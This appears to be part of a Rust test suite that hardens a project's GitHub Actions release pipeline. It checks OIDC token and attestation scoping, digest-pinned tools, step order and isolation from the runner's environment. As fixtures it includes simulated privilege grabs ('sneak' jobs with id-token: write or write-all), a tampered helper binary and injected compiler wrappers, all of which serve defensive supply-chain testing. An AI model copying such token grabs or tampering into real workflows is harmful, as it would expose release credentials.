                    Ok(format!("{scope}: {value}"))
                }
                _ => Err(format!("its rights are not read: {text}")),
            })
            .collect()
    }

    /// The faults of the permissions of the OIDC token and of the attestations in the workflows of
    /// `dir`: each file `.yml` or `.yaml`, a permission `write-all` anywhere, and either key outside
    /// the job `publish` of `release.yml`.
    fn token_faults(dir: &Path) -> Vec<String> {
        let mut faults = Vec::new();
        let mut files: Vec<PathBuf> = std::fs::read_dir(dir)
            .expect("the workflows")
            .map(|entry| entry.expect("an entry").path())
            .filter(|path| {
                path.extension()
                    .is_some_and(|ext| ext == "yml" || ext == "yaml")
            })
            .collect();
        files.sort();
        assert!(!files.is_empty(), "no workflow in {}", dir.display());
        for path in files {
            let name = path
                .file_name()
                .expect("a name")
                .to_string_lossy()
                .into_owned();
            let text = std::fs::read_to_string(&path).expect("a workflow");
            // A key counts wherever it stands on a line that is not a comment: in a block of
            // permissions, or in an inline map such as `permissions: { id-token: write }`.
            // The key is read with its quotes taken away and no space before its colon, so
            // `"id-token": write` and `'attestations' : write` count as the plain keys.
            let names = |text: &str, key: &str| {
                text.lines()
                    .map(str::trim)
                    .filter(|line| !line.starts_with('#'))
                    .map(|line| {
                        let bare: String =
                            line.chars().filter(|c| *c != '"' && *c != '\'').collect();
                        let mut plain = bare.replace(" :", ":");
                        while plain.contains(" :") {
                            plain = plain.replace(" :", ":");
                        }
                        plain
                    })
                    .any(|line| line.contains(key))
            };
            let (top, jobs) = workflow_jobs(&text);
            // A right of the whole workflow reaches each job that names none of its own. With no
            // word at all, the default of the repository does.
            match rights(&top) {
                Ok(rights) => {
                    if rights.iter().any(|right| right.ends_with(": write")) {
                        faults.push(format!("{name} gives a write right to every job"));
                    }
                    if name == "release.yml" && !rights.is_empty() {
                        faults.push(format!("{name} names no safe default of its rights"));
                    }
                }
                Err(detail) => faults.push(format!("{name}: {detail}")),
            }
            if jobs.iter().any(|(_, body)| body.contains("write-all")) {
                faults.push(format!("{name}: a job gives write-all"));
            }
            for permission in ["id-token:", "attestations:"] {
                for (job, body) in &jobs {
                    let holds = names(body, permission);
                    if holds != (name == "release.yml" && job == "publish") {
                        faults.push(format!("{name}: the job {job} and {permission}"));
                    }
                }
            }
        }
        faults
    }

    /// Only `publish` may ask for an OIDC token or write an attestation: a token of the wider
    /// workflow would let a job of the build or the tests make a statement. Every workflow file
    /// counts, a new one too.
    #[test]
    fn only_publish_mints_a_token_and_writes_attestations() {
        let dir = root().join(".github/workflows");
        assert_eq!(token_faults(&dir), Vec::<String>::new());
        // A new workflow that gives the token to a job of its own, or write-all, is caught.
        let copy = tempfile::tempdir().expect("a directory");
        for entry in std::fs::read_dir(&dir).expect("the workflows") {
            let entry = entry.expect("an entry");
            std::fs::copy(entry.path(), copy.path().join(entry.file_name())).expect("a copy");
        }
        std::fs::write(
            copy.path().join("extra.yaml"),
            "name: Extra\non: push\npermissions: write-all\njobs:\n  sneak:\n    runs-on: ubuntu-24.04\n    permissions:\n      id-token: write\n    steps:\n      - run: true\n  inline:\n    runs-on: ubuntu-24.04\n    permissions: { contents: read, attestations: write }\n    steps:\n      - run: true\n  quoted:\n    runs-on: ubuntu-24.04\n    permissions:\n      \"id-token\" : write\n    steps:\n      - run: true\n  single:\n    runs-on: ubuntu-24.04\n    permissions: { 'attestations': write }\n    steps:\n      - run: true\n",
        )
        .expect("a workflow");
        // The same faults in a workflow whose jobs stand four spaces in.
        std::fs::write(
            copy.path().join("deep.yml"),
            "name: Deep\non: push\njobs:\n    deep:\n        runs-on: ubuntu-24.04\n        permissions:\n            id-token: write\n        steps:\n            - run: true\n    \"flat\":\n        runs-on: ubuntu-24.04\n        permissions: { attestations: write }\n        steps:\n            - run: true\n    whole: { runs-on: ubuntu-24.04, permissions: { id-token: write }, steps: [{ run: true }] }\n",
        )
        .expect("a workflow");
        let faults = token_faults(copy.path());
        assert!(
            faults.contains(&"extra.yaml: its rights are not read: write-all".to_owned()),
            "{faults:?}"
        );
        assert!(
            faults.contains(&"extra.yaml: the job sneak and id-token:".to_owned()),
            "{faults:?}"
        );
        assert!(
            faults.contains(&"extra.yaml: the job inline and attestations:".to_owned()),
            "{faults:?}"
        );
        assert!(
            faults.contains(&"extra.yaml: the job quoted and id-token:".to_owned()),
            "{faults:?}"
        );
        assert!(
            faults.contains(&"extra.yaml: the job single and attestations:".to_owned()),
            "{faults:?}"
        );
        for fault in [
            "deep.yml: the job deep and id-token:",
            "deep.yml: the job flat and attestations:",
            "deep.yml: the job whole and id-token:",
        ] {
            assert!(faults.contains(&fault.to_owned()), "{fault}: {faults:?}");
        }
    }

    /// A right that `release.yml` gives to the whole workflow reaches the job `site`, which names
    /// none of its own. Each such right is caught, and so is a workflow that names no default.
    #[test]
    fn a_write_right_of_the_whole_workflow_is_caught() {
        let good = release_workflow();
        let write = "gives a write right to every job";
        for (rights, says) in [
            ("permissions:\n  contents: write\n", write),
            ("permissions:\n  packages: write\n", write),
            ("permissions: { contents: write }\n", write),
            ("permissions:\n  contents:\n    write\n", write),
            (
                "\"permissions\" :\n  # a word\n  'contents' : \"write\" # why\n",
                write,
            ),
            (
                "permissions:\n  contents: read\n",
                "names no safe default of its rights",
            ),
        ] {
            let changed = good.replacen("\npermissions: {}\n", &format!("\n{rights}"), 1);
            assert_ne!(changed, good);
            let faults = faults_of("release.yml", &changed);
            assert!(
                faults.contains(&format!("release.yml {says}")),
                "{rights:?}: {faults:?}"
            );
        }
        // Another workflow: no word on its rights, and forms that the reader does not take.
        for (rights, says) in [
            ("", "it names no default of its rights"),
            ("permissions:\n", "it names no default of its rights"),
            (
                "permissions: write-all\n",
                "its rights are not read: write-all",
            ),
            ("permissions: *all\n", "its rights are not read: *all"),
            (
                "permissions:\n  contents: >-\n    write\n",
                "its rights are not read: contents: >-     write",
            ),
        ] {
            let text = format!("name: Other\non: push\n{rights}jobs:\n  one:\n    steps: []\n");
            assert_eq!(
                faults_of("other.yml", &text),
                [format!("other.yml: {says}")]
            );
        }
    }

    /// The same words outside the mapping give no right.
    #[test]
    fn a_description_that_names_a_write_right_passes() {
        let text = "name: \"Docs: contents: write\"\non:\n  workflow_dispatch:\n    inputs:\n      what:\n        description: \"permissions: write, id-token: write\"\npermissions:\n  contents: read\njobs:\n  one:\n    steps: []\n";
        assert_eq!(faults_of("docs.yml", text), Vec::<String>::new());
    }

    /// The faults of one workflow `name` of the text `text`.
    fn faults_of(name: &str, text: &str) -> Vec<String> {
        let dir = tempfile::tempdir().expect("a directory");
        std::fs::write(dir.path().join(name), text).expect("a workflow");
        token_faults(dir.path())
    }

    /// The order of the steps around the statements: the check of the commit before the login and
    /// any write, the draft, the two statements and their check, and only then the final stage,
    /// which pushes the image and publishes. None of these steps runs on a condition or goes on
    /// after a failure, so a step that fails stops the final stage.
    #[test]
    fn the_attestations_come_before_the_final_stage() {
        let job = job();
        let names = names(&job);
        let at = |name: &str| {
            names
                .iter()
                .position(|found| found == name)
                .unwrap_or_else(|| panic!("publish has no step {name}"))
        };
        let order = [
            "Check the helper",
            "Check the commit",
            "Log in to the registry",
            "Publish the draft",
            "Attest the files",
            "Attest the image",
            "Check the statements",
            "Publish the release",
        ];
        for pair in order.windows(2) {
            assert!(
                at(pair[0]) < at(pair[1]),
                "{} does not come before {}",
                pair[0],
                pair[1]
            );
        }
        for name in &order[1..] {
            let found = step(&job, name);
            for word in ["if:", "continue-on-error:"] {
                assert!(
                    !found.lines().any(|line| line.trim().starts_with(word)),
                    "{name} has {word}"
                );
            }
        }
    }

    /// The `with` block of the action step `name`, its lines as the file writes them, trimmed.
    fn with(job: &str, name: &str) -> Vec<String> {
        let step = step(job, name);
        let lines: Vec<&str> = step.lines().collect();
        let at = lines
            .iter()
            .position(|line| line.trim() == "with:")
            .unwrap_or_else(|| panic!("{name} has no with"));
        lines[at + 1..]
            .iter()
            .take_while(|line| line.starts_with("          "))
            .map(|line| line.trim().to_owned())
            .collect()
    }

    /// The line of the macOS archive in the statement of the files: empty where the plan names none.
    const MACOS_SUBJECT: &str = "${{ needs.plan.outputs.macos == 'true' && format('{0}/release-payload/tadoru-{1}-macos-arm64.tar.gz', runner.temp, needs.plan.outputs.version) || '' }}";

    /// The statement of the files names each asset of the helper and nothing else, and the
    /// statement of the image names the image of the plan by the digest of the build, and stays
    /// out of the registry. The check of the statements reads both.
    #[test]
    fn the_attestations_name_each_asset() {
        let job = job();
        let build = std::fs::read_to_string(root().join("xtask/src/build.rs")).expect("build.rs");
        assert!(build.contains("pub const SCRIPT: &str = \"tadoru-install.sh\";"));
        let payload = "${{ runner.temp }}/release-payload/";
        let version = "${{ needs.plan.outputs.version }}";
        let files = with(&job, "Attest the files");
        assert_eq!(
            files,
            [
                "subject-path: |".to_owned(),
                format!("{payload}tadoru-{version}-linux-amd64.tar.gz"),
                format!("{payload}tadoru-{version}-linux-arm64.tar.gz"),
                MACOS_SUBJECT.to_owned(),
                format!("{payload}tadoru-install.sh"),
                format!("{payload}tadoru-image-digest.txt"),
                format!("{payload}SHA256SUMS"),
            ]
        );
        assert_eq!(
            with(&job, "Attest the image"),
            [
                "subject-name: ${{ needs.plan.outputs.image }}",
                "subject-digest: ${{ needs.build.outputs.image-digest }}",
                "push-to-registry: false",
            ]
        );
        for (name, id) in [
            ("Attest the files", "attest-files"),
            ("Attest the image", "attest-image"),
        ] {
            let found = step(&job, name);
            assert!(
                found.lines().any(|line| line.trim() == format!("id: {id}")),
                "{name} has no id {id}"
            );
            assert!(
                found.contains("uses: actions/attest-build-provenance@"),
                "{name} runs another action"
            );
        }
        for (name, variable, value) in ["Check the statements", "Publish the release"]
            .into_iter()
            .flat_map(|name| {
                [
                    (
                        "FILES_BUNDLE",
                        "${{ steps.attest-files.outputs.bundle-path }}",
                    ),
                    (
                        "IMAGE_BUNDLE",
                        "${{ steps.attest-image.outputs.bundle-path }}",
                    ),
                    ("SUMS", "${{ needs.build.outputs.sums }}"),
                    ("IMAGE_DIGEST", "${{ needs.build.outputs.image-digest }}"),
                ]
                .map(|(variable, value)| (name, variable, value))
            })
        {
            let env = step_env(&step(&job, name));
            assert!(
                env.contains(&(variable.to_owned(), value.to_owned())),
                "{name} lacks {variable}"
            );
        }
        let script = script(&step(&job, "Check the statements"));
        assert!(script.contains("--files \"$FILES_BUNDLE\" --image \"$IMAGE_BUNDLE\""));
    }

    /// No action is pinned to a placeholder of zeros, so the workflow never lands with an action
    /// that GitHub cannot find.
    #[test]
    fn no_action_waits_for_its_pin() {
        let placeholder = format!("@{} #", "0".repeat(40));
        for line in release_workflow().lines() {
            assert!(
                !line.contains(&placeholder),
                "release.yml still pins a placeholder: {}",
                line.trim()
            );
        }
    }

    /// "Check the commit" stops the job before any write where the commit of the run, of the plan
    /// job or of plan.json differs, where SHA256SUMS is not the one of the build, or where a file
    /// of the payload is not the one that SHA256SUMS lists.
    #[test]
    fn a_run_of_another_commit_stops_before_any_write() {
        let other = "4444444444444444444444444444444444444444";
        type Change = dyn Fn(&mut Runner);
        let cases: [(&str, &Change); 10] = [
            ("another GITHUB_SHA", &|runner| {
                runner.set("INHERIT_GITHUB_SHA", other);
            }),
            ("another planned commit", &|runner| {
                runner.set("PLANNED", other);
            }),
            ("another sha in plan.json", &|runner| {
                runner.set("PLAN_SHA", other);
            }),
            ("another SHA256SUMS", &|runner| {
                runner.set("SUMS", &"5".repeat(64));
            }),
            ("a changed archive", &|runner| {
                let file = runner.path("fake/payload/tadoru-0.1.0-alpha.7-linux-arm64.tar.gz");
                std::fs::write(file, "other bytes").expect("write");
            }),
            ("a list with no image digest", &|runner| {
                let mut files = PAYLOAD_FILES.to_vec();
                files.remove(2);
                let sums = write_payload(&runner.path("fake/payload"), &files);
                runner.set("SUMS", &sums);
            }),
            ("another version", &|runner| {
                runner.set("VERSION", "0.1.0-alpha.8");
            }),
            ("a macOS archive of the plan alone", &|runner| {
                runner.set("MACOS", "true");
            }),
            ("a macOS archive that the plan does not name", &|runner| {
                runner.with_macos_archive();
            }),
            ("a plan job with no word on macOS", &|runner| {
                runner.set("MACOS", "");
            }),
        ];
        for (case, change) in cases {
            let Some(mut runner) = Runner::new() else {
                return;
            };
            change(&mut runner);
            assert_eq!(runner.job().as_deref(), Some("Check the commit"), "{case}");
            assert!(runner.helper().is_empty(), "{case}: the helper ran");
            assert!(!runner.log().contains("attest "), "{case}: a statement");
            assert!(
                !runner.log().contains("skopeo login"),
                "{case}: the login ran"
            );
        }
    }

    /// A payload with the macOS archive passes where the plan names it.
    #[test]
    fn a_payload_with_the_macos_archive_of_the_plan_is_published() {
        let Some(mut runner) = Runner::new() else {
            return;
        };
        runner.with_macos_archive();
        runner.set("MACOS", "true");
        assert_eq!(runner.job(), None);
        assert_eq!(runner.helper().len(), 3);
    }

    /// A check of the statements that fails stops the job before the final stage: no image and
    /// no publication.
    #[test]
    fn a_failed_check_of_the_statements_publishes_nothing() {
        let Some(mut runner) = Runner::new() else {
            return;
        };
        runner.set("FAKE_STATEMENTS_EXIT", "1");
        assert_eq!(runner.job().as_deref(), Some("Check the statements"));
        assert_eq!(
            runner.helper(),
            [stage("draft", &runner), statements(&runner)]
        );
        let log = runner.log();
        let first = log
            .find("attest Attest the files")
            .expect("the statement of the files");
        let second = log
            .find("attest Attest the image")
            .expect("the statement of the image");
        let draft = log
            .find("helper release publish --stage draft")
            .expect("the draft");
        assert!(draft < first && first < second, "{log}");
    }

    #[test]
    fn a_final_stage_that_proves_nothing_fails() {
        let Some(mut runner) = Runner::new() else {
            return;
        };
        runner.set("FAKE_VERIFIED", "next=check");
        assert_eq!(runner.job().as_deref(), Some("Publish the release"));
    }

    /// Whatever gh the runner has, a recent one, an old one, none or one that hangs, the job
    /// downloads the checked release, and its link in release-bin is the gh of the later steps.
    #[test]
    fn the_pinned_gh_is_used_whatever_the_runner_has() {
        for (answer, hang, missing) in [
            (GH_NEW, false, false),
            ("gh version 2.105.0 (2026-12-01)", false, false),
            ("gh version 2.103.3 (2026-10-01)", false, false),
            (GH_NEW, false, true),
            (GH_NEW, true, false),
        ] {
            let Some(mut runner) = Runner::new() else {
                return;
            };
            runner.set("FAKE_GH", answer);
            if hang {
                let gh = runner.path("bin/gh").display().to_string();
                runner.set("FAKE_HANG", &gh);
            }
            if missing {
                std::fs::remove_file(runner.path("bin/gh")).expect("no gh");
            }
            assert_eq!(runner.job(), None, "{answer}");
            assert_eq!(runner.log().matches("curl ").count(), 1, "{answer}");
            let bin = runner.temp().join("release-bin");
            assert_eq!(runner.lines("path"), [bin.display().to_string()]);
            let gh = format!("path-gh={}/gh ", bin.display());
            let seen: Vec<String> = runner
                .log()
                .lines()
                .filter(|line| line.starts_with("sees-helper "))
                .map(str::to_owned)
                .collect();
            assert_eq!(
                seen.len(),
                3,
                "two stages and the check of the statements: {answer}"
            );
            assert!(seen.iter().all(|line| line.contains(&gh)), "{seen:?}");
        }
    }

    /// A download of another digest, or a release that answers an old version, stops the job
    /// before the helper.
    #[test]
    fn a_gh_that_cannot_be_replaced_stops_the_job() {
        let Some(mut runner) = Runner::new() else {
            return;
        };
        runner.set("FAKE_GH", "gh version 2.103.3 (2026-10-01)");
        runner.set("GH_SHA256", &"0".repeat(64));
        assert_eq!(runner.job().as_deref(), Some("Check gh"));
        assert!(runner.helper().is_empty());

        let Some(mut runner) = Runner::new() else {
            return;
        };
        runner.set("FAKE_GH", "fail");
        // The installed gh does not answer either.
        let installed = runner.temp().join("release-bin/gh");
        runner.set("FAKE_HANG", &installed.display().to_string());
        assert_eq!(runner.job().as_deref(), Some("Check gh"));
        assert!(runner.helper().is_empty());
    }

    /// A skopeo that is not the one of the package stops the job at "Check skopeo", before the
    /// helper: none, another version, one that hangs, one of another owner, one that others can
    /// write, and no policy beside it.
    #[test]
    fn a_skopeo_that_is_not_the_package_stops_the_job() {
        type Change = fn(&mut Runner);
        let cases: [(&str, Change); 6] = [
            ("missing", |runner| {
                std::fs::remove_file(runner.path("fake/usr-bin/skopeo")).expect("gone");
            }),
            ("version", |runner| {
                write(
                    &runner.path("fake/skopeo"),
                    "skopeo version 1.14.0\n",
                    0o644,
                );
            }),
            ("hang", |runner| {
                let skopeo = runner.path("fake/usr-bin/skopeo");
                runner.set("FAKE_HANG", &skopeo.display().to_string());
            }),
            ("owner", |runner| {
                runner.set("FAKE_STAT", "1000 755");
            }),
            ("mode", |runner| {
                runner.set("FAKE_STAT", "0 775");
            }),
            ("policy", |runner| {
                std::fs::remove_file(runner.path("fake/policy.json")).expect("gone");
            }),
        ];
        for (case, change) in cases {
            let Some(mut runner) = Runner::new() else {
                return;
            };
            change(&mut runner);
            assert_eq!(runner.job().as_deref(), Some("Check skopeo"), "{case}");
            assert!(runner.helper().is_empty(), "{case}");
        }
    }

    /// A login file that an earlier job left never counts. A login that writes nothing stops the
    /// job at the login.
    #[test]
    fn a_login_that_an_earlier_job_left_never_counts() {
        let Some(mut runner) = Runner::new() else {
            return;
        };
        write(
            &runner.temp().join("registry-auth.json"),
            "{\"auths\":{}}",
            0o600,
        );
        runner.set("FAKE_LOGIN", "none");
        assert_eq!(runner.job().as_deref(), Some("Log in to the registry"));
        assert!(runner.helper().is_empty());
    }

    /// The plan and each step of publication that runs gh, skopeo or the helper unset the same
    /// variables of the runner, and name the host of gh.
    #[test]
    fn plan_and_publish_clear_the_same_variables_of_the_runner() {
        let (_, plan) = jobs(&release_workflow())
            .into_iter()
            .find(|(name, _)| name == "plan")
            .expect("release.yml has a job plan");
        let publish = job();
        let steps = [
            step(&plan, "Plan the release"),
            step(&publish, "Log in to the registry"),
            step(&publish, "Publish the draft"),
            step(&publish, "Check the statements"),
            step(&publish, "Publish the release"),
        ];
        let unset = |step: &str| {
            let script = script(step);
            let mut words = Vec::new();
            let mut inside = false;
            for line in script.lines().map(str::trim) {
                inside = inside || line.starts_with("unset ");
                if inside {
                    words.extend(line.split_whitespace().filter(|word| *word != "\\"));
                    if !line.ends_with('\\') {
                        break;
                    }
                }
            }
            assert!(!words.is_empty(), "the step unsets no variable");
            words.join(" ")
        };
        for step in &steps {
            assert_eq!(unset(step), unset(&steps[0]));
            assert!(step_env(step).contains(&("GH_HOST".to_owned(), "github.com".to_owned())));
        }
        for name in [
            "XDG_CONFIG_HOME",
            "DOCKER_CONFIG",
            "CONTAINERS_REGISTRIES_CONF",
            "GH_ENTERPRISE_TOKEN",
        ] {
            assert!(unset(&steps[0]).contains(name), "{name}");
        }
    }

    /// `plan` and `publish` take gh in one way.
    #[test]
    fn plan_and_publish_check_gh_the_same_way() {
        let (_, plan) = jobs(&release_workflow())
            .into_iter()
            .find(|(name, _)| name == "plan")
            .expect("release.yml has a job plan");
        let (plan, publish) = (step(&plan, "Check gh"), step(&job(), "Check gh"));
        assert_eq!(script(&plan), script(&publish));
        assert_eq!(step_env(&plan), step_env(&publish));
    }

    /// `plan` runs the helper with a home of its own, and the helper runs `cargo metadata`. So
    /// the first step that names the files keeps the cargo and rustup of the runner, from the
    /// home of the runner, or from the variables that the runner sets.
    #[test]
    fn plan_keeps_the_cargo_and_rustup_of_the_runner() {
        let (_, plan) = jobs(&release_workflow())
            .into_iter()
            .find(|(name, _)| name == "plan")
            .expect("release.yml has a job plan");
        let names = names(&plan);
        let at = |name: &str| names.iter().position(|found| found == name).expect(name);
        assert!(at("Name the files") < at("Plan the release"));
        let env = step_env(&step(&plan, "Plan the release"));
        assert!(env.contains(&(
            "HOME".to_owned(),
            "${{ runner.temp }}/release-home".to_owned()
        )));
        let script = script(&step(&plan, "Name the files"));
        for (set, cargo, rustup) in [
            (false, "/runner/.cargo", "/runner/.rustup"),
            (true, "/opt/cargo", "/opt/rustup"),
        ] {
            let dir = tempfile::tempdir().expect("a temporary directory");
            let mut command = Command::new("bash");
            command
                .args(["--noprofile", "--norc", "-eo", "pipefail", "-c", &script])
                .env("HOME", "/runner")
                .env("RUNNER_TEMP", dir.path())
                .env("GITHUB_ENV", dir.path().join("env"))
                .env("GITHUB_PATH", dir.path().join("path"))
                .env_remove("CARGO_HOME")
                .env_remove("RUSTUP_HOME");
            if set {
                command.env("CARGO_HOME", cargo).env("RUSTUP_HOME", rustup);
            }
            assert!(command.status().expect("bash starts").success());
            let env = std::fs::read_to_string(dir.path().join("env")).expect("the env");
            assert_eq!(env, format!("CARGO_HOME={cargo}\nRUSTUP_HOME={rustup}\n"));
        }
    }

    /// The login and the helper run with the new home of the job, the explicit login file, and the
    /// checked gh and skopeo. The configuration in the home of the runner reaches none of them.
    #[test]
    fn publish_reads_no_configuration_of_the_runner_home() {
        let Some(mut runner) = Runner::new() else {
            return;
        };
        // The environment of the runner names another place, login and host for each of them.
        let elsewhere = runner.path(".config").display().to_string();
        for name in [
            "XDG_CONFIG_HOME",
            "XDG_DATA_HOME",
            "XDG_RUNTIME_DIR",
            "DOCKER_CONFIG",
            "CONTAINERS_CONF",
            "CONTAINERS_REGISTRIES_CONF",
            "CONTAINERS_STORAGE_CONF",
            "REGISTRIES_CONFIG_PATH",
            "GH_ENTERPRISE_TOKEN",
            "GITHUB_ENTERPRISE_TOKEN",
            "GH_REPO",
        ] {
            runner.set(&format!("INHERIT_{name}"), &elsewhere);
        }
        runner.set("INHERIT_GH_HOST", "github.example.invalid");
        for (name, text) in [
            (
                ".config/containers/policy.json",
                "{\"default\":[{\"type\":\"reject\"}]}",
            ),
            (".config/containers/registries.conf", "[[registry]]\n"),
            (
                ".config/containers/registries.conf.d/x.conf",
                "[[registry]]\n",
            ),
            (".config/containers/auth.json", "{}"),
            (".config/gh/config.yml", "git_protocol: ssh\n"),
        ] {
            write(&runner.path(name), text, 0o644);
        }
        assert_eq!(runner.job(), None);
        let temp = runner.temp().display().to_string();
        let want = format!(
            "home={temp}/release-home gh={temp}/release-home/gh auth={temp}/registry-auth.json \
             files=0 path-gh={temp}/release-bin/gh path-skopeo={temp}/release-bin/skopeo \
             inherited=0 host=github.com"
        );
        let seen: Vec<String> = runner
            .log()
            .lines()
            .filter_map(|line| line.split_once(' '))
            .filter(|(who, _)| *who == "sees-skopeo" || *who == "sees-helper")
            .map(|(_, rest)| rest.to_owned())
            .collect();
        assert_eq!(
            seen.len(),
            4,
            "the login, two stages and the check of the statements"
        );
        for line in seen {
            assert!(line.starts_with(&want), "{line}");
        }
    }

    /// `build` frees disk before it builds, and installs mise from its release, checked by the
    /// digest of the console job of ci.yml before it runs, and before any step calls it.
    #[test]
    fn build_frees_disk_and_installs_a_checked_mise() {
        let (_, build) = jobs(&release_workflow())
            .into_iter()
            .find(|(name, _)| name == "build")
            .expect("release.yml has a job build");
        let names = names(&build);
        let at = |name: &str| names.iter().position(|found| found == name).expect(name);
        assert!(at("Free disk space") < at("Install the tools of the build"));
        assert!(at("Install mise") < at("Check the tools"));
        assert!(at("Check the tools") < at("Install the tools of the build"));
        let install: Vec<String> = script(&step(&build, "Install mise"))
            .lines()
            .map(str::to_owned)
            .collect();
        let line = |text: &str| {
            install
                .iter()
                .position(|found| found == text)
                .unwrap_or_else(|| panic!("Install mise lacks `{text}`"))
        };
        let checked =
            line("echo \"$MISE_SHA256  $RUNNER_TEMP/mise-bin/mise\" | sha256sum --check --strict");
        assert!(checked < line("chmod 0755 \"$RUNNER_TEMP/mise-bin/mise\""));
        assert!(checked < line("echo \"$RUNNER_TEMP/mise-bin\" >> \"$GITHUB_PATH\""));
        let pins = |text: &str| -> Vec<String> {
            text.lines()
                .map(str::trim)
                .filter(|line| {
                    line.starts_with("MISE_VERSION: ") || line.starts_with("MISE_SHA256: ")
                })
                .map(str::to_owned)
                .collect()
        };
        let (_, release) = jobs(&release_workflow())
            .into_iter()
            .find(|(name, _)| name == "console")
            .expect("release.yml has a job console");
        assert_eq!(
            pins(&release),
            pins(&build),
            "console and build pin two mises"
        );
        assert_eq!(
            script(&step(&release, "Install mise")),
            script(&step(&build, "Install mise"))
        );
        let (_, console) = jobs(&super::workflow("ci.yml"))
            .into_iter()
            .find(|(name, _)| name == "console")
            .expect("ci.yml has a job console");
        assert_eq!(pins(&build).len(), 2, "build pins no mise");
        assert_eq!(
            pins(&build),
            pins(&console),
            "build and the console job pin two mises"
        );
    }

    /// A refused login, even one that leaves a file, a login that leaves no file, and a file
    /// that others can read each stop the job before the helper.
    #[test]
    fn a_login_that_is_refused_or_not_private_stops_the_job() {
        for login in ["refuse", "none", "wide"] {
            let Some(mut runner) = Runner::new() else {
                return;
            };
            runner.set("FAKE_LOGIN", login);
            assert_eq!(
                runner.job().as_deref(),
                Some("Log in to the registry"),
                "{login}"
            );
            assert!(runner.helper().is_empty(), "{login}");
        }
    }

    /// A helper whose digest is not the one of the plan never runs.
    #[test]
    fn a_changed_helper_never_runs() {
        let Some(runner) = Runner::new() else { return };
        let mut job = runner.job.clone();
        // The helper changes after the plan names it: the download of the payload rewrites it.
        let at = job
            .find("      - name: Download the payload")
            .expect("the step");
        job.insert_str(
            at,
            "      - name: Change the helper\n        run: |\n          echo '# more' >> \"$RUNNER_TEMP/release-helper/xtask\"\n          chmod 0755 \"$RUNNER_TEMP/release-helper/xtask\"\n",
        );
        let runner = Runner { job, ..runner };
        assert_eq!(runner.job().as_deref(), Some("Check the helper"));
        assert!(runner.helper().is_empty());
    }
}

/// The notes of a release group the changes by the labels that each pull request carries. A label
/// that no pull request carries groups nothing, and the last group takes the rest.
#[test]
fn the_release_notes_group_by_the_labels_of_the_pull_requests() {
    let path = root().join(".github/release.yml");
    let text = std::fs::read_to_string(&path).expect(".github/release.yml");
    let known = [
        "feat",
        "fix",
        "perf",
        "docs",
        "test",
        "build",
        "ci",
        "chore",
        "refactor",
        "dependencies",
        "duplicate",
        "invalid",
        "wontfix",
    ];
    let lists: Vec<&str> = text
        .lines()
        .filter_map(|line| line.trim().strip_prefix("labels: ["))
        .map(|rest| rest.strip_suffix(']').expect("a list on one line"))
        .collect();
    let (last, groups) = lists.split_last().expect("groups of labels");
    assert_eq!(*last, "\"*\"", "the last group does not take the rest");
    for label in groups.iter().flat_map(|list| list.split(", ")) {
        assert!(
            known.contains(&label),
            "no pull request carries the label {label}"
        );
    }
    for label in ["feat", "fix", "perf", "docs", "test", "chore"] {
        assert!(
            groups
                .iter()
                .any(|list| list.split(", ").any(|found| found == label)),
            "the notes have no group for {label}"
        );
    }
}

/// The build of the helper takes no target, compiler, flag, wrapper or target directory from the
/// runner, and builds for the host that rustc names. It runs the step of `plan` against a fake
/// `cargo` and `rustc` that log their arguments and their environment.
#[cfg(unix)]
#[test]
fn the_helper_build_takes_no_inherited_target_or_compiler() {
    use std::os::unix::fs::PermissionsExt;
    let (_, plan) = jobs(&release_workflow())
        .into_iter()
        .find(|(name, _)| name == "plan")
        .expect("release.yml has a job plan");
    let step = steps(&plan)
        .into_iter()
        .find(|step| step.starts_with("name: Build the helper"))
        .expect("the build of the helper");
    let script = publish_job::script(&step);
    let dir = tempfile::tempdir().expect("a temporary directory");
    let bin = dir.path().join("bin");
    std::fs::create_dir(&bin).expect("bin");
    for tool in ["bash", "env", "sed"] {
        let path = std::env::var_os("PATH")
            .and_then(|path| {
                std::env::split_paths(&path)
                    .map(|dir| dir.join(tool))
                    .find(|candidate| candidate.is_file())
            })
            .unwrap_or_else(|| panic!("this host has no {tool}"));
        std::os::unix::fs::symlink(path, bin.join(tool)).expect("a link");
    }
    // The build runs with an empty environment, so the fakes log to a path of their own.
    let file = dir.path().join("log").display().to_string();
    let log = format!("echo \"$0 $*\" >> '{file}'\nenv | sed 's/^/env /' >> '{file}'\n");
    let host = "printf 'rustc 1.100.0\\nhost: x86_64-unknown-linux-gnu\\n'\n";
    for (name, text) in [
        ("cargo", format!("#!/bin/sh\n{log}")),
        ("rustc", format!("#!/bin/sh\n{log}{host}")),
    ] {
        let path = bin.join(name);
        std::fs::write(&path, text).expect("a fake");
        std::fs::set_permissions(&path, std::fs::Permissions::from_mode(0o755)).expect("the mode");
    }
    let env = dir.path().join("github-env");
    let ran = std::process::Command::new(bin.join("bash"))
        .args(["-c", &script])
        .current_dir(root())
        .env_clear()
        .env("PATH", &bin)
        .env("HOME", dir.path().join("home"))
        .env("CHANNEL", "1.100.0")
        .env("GITHUB_ENV", &env)
        .env("GITHUB_OUTPUT", dir.path().join("github-output"))
        .env("CARGO_BUILD_TARGET", "wasm32-unknown-unknown")
        .env("RUSTC", "/elsewhere/rustc")
        .env("RUSTFLAGS", "-Cpanic=abort")
        .env("RUSTC_WRAPPER", "/elsewhere/wrapper")
        .env("CARGO_TARGET_DIR", "/elsewhere/target")
        .output()
        .expect("bash starts");
    assert!(
        ran.status.success(),
        "{}",
        String::from_utf8_lossy(&ran.stderr)
    );
    let said = std::fs::read_to_string(&file).expect("the log");
    let calls: Vec<&str> = said
        .lines()
        .filter(|line| !line.starts_with("env "))
        .collect();
    assert_eq!(calls.len(), 2, "{said}");
    assert!(calls[0].ends_with("rustc -vV"), "{said}");
    assert!(
        calls[1]
            .ends_with("cargo build --release --locked -p xtask --target x86_64-unknown-linux-gnu"),
        "{said}"
    );
    for name in [
        "CARGO_BUILD_TARGET",
        "RUSTC=",
        "RUSTFLAGS",
        "RUSTC_WRAPPER",
        "CARGO_TARGET_DIR",
    ] {
        assert!(
            !said.contains(&format!("env {name}")),
            "{name} reaches cargo"
        );
    }
    assert!(said.contains("env RUSTUP_TOOLCHAIN=1.100.0\n"));
    let written = std::fs::read_to_string(&env).expect("GITHUB_ENV");
    assert_eq!(
        written,
        "HELPER_BUILT=target/x86_64-unknown-linux-gnu/release/xtask\n"
    );
}

/// What the text of the one-line install script, `packaging/tadoru-install.sh`, holds. The tests
/// of `installer.rs` run it, and these read it, so a rule holds on a path that no run takes too.
mod install_script {
    use super::packaged;

    /// The script, as text.
    fn script() -> String {
        packaged("tadoru-install.sh")
    }

